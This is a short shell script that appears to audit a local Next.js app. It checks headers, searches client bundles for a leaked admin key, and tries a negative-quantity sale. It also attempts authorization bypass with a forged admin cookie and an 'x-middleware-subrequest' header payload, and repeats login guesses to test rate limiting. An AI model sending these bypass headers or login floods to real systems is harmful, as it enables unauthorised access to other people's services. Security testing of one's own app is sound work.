B=http://localhost:3000
run(){ echo "\$ $1"; eval "$1" 2>&1 | tr -d '\r'; echo; }
case $1 in
headers) run "curl -sI $B/login | grep -iv -E '^(date|etag|connection|keep-alive|vary|link):'";;
secret) run "grep -rhoE '.{0,40}demo-admin-key-7f3a91.{0,10}' .next/static || echo 'no match in .next/static'";;
bad) run "curl -s -w '\nHTTP %{http_code}\n' -X POST $B/api/sales -H 'Content-Type: application/json' -H \"Cookie: \$COOKIE\" -d '{\"productId\":1,\"quantity\":-500,\"recordedBy\":\"owner\"}'";;
authz) run "curl -s -w '\nHTTP %{http_code}\n' $B/api/customers"
  run "curl -s -w '\nHTTP %{http_code}\n' -H 'Cookie: session=admin' $B/api/customers"
  run "curl -s -w '\nHTTP %{http_code}\n' -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware' $B/api/customers";;
rate) run "for i in 1 2 3 4 5 6 7; do curl -s -o /dev/null -w \"attempt \$i: HTTP %{http_code}\\n\" -X POST $B/api/login -H 'Content-Type: application/json' -d '{\"password\":\"guess\"}'; done";;
esac
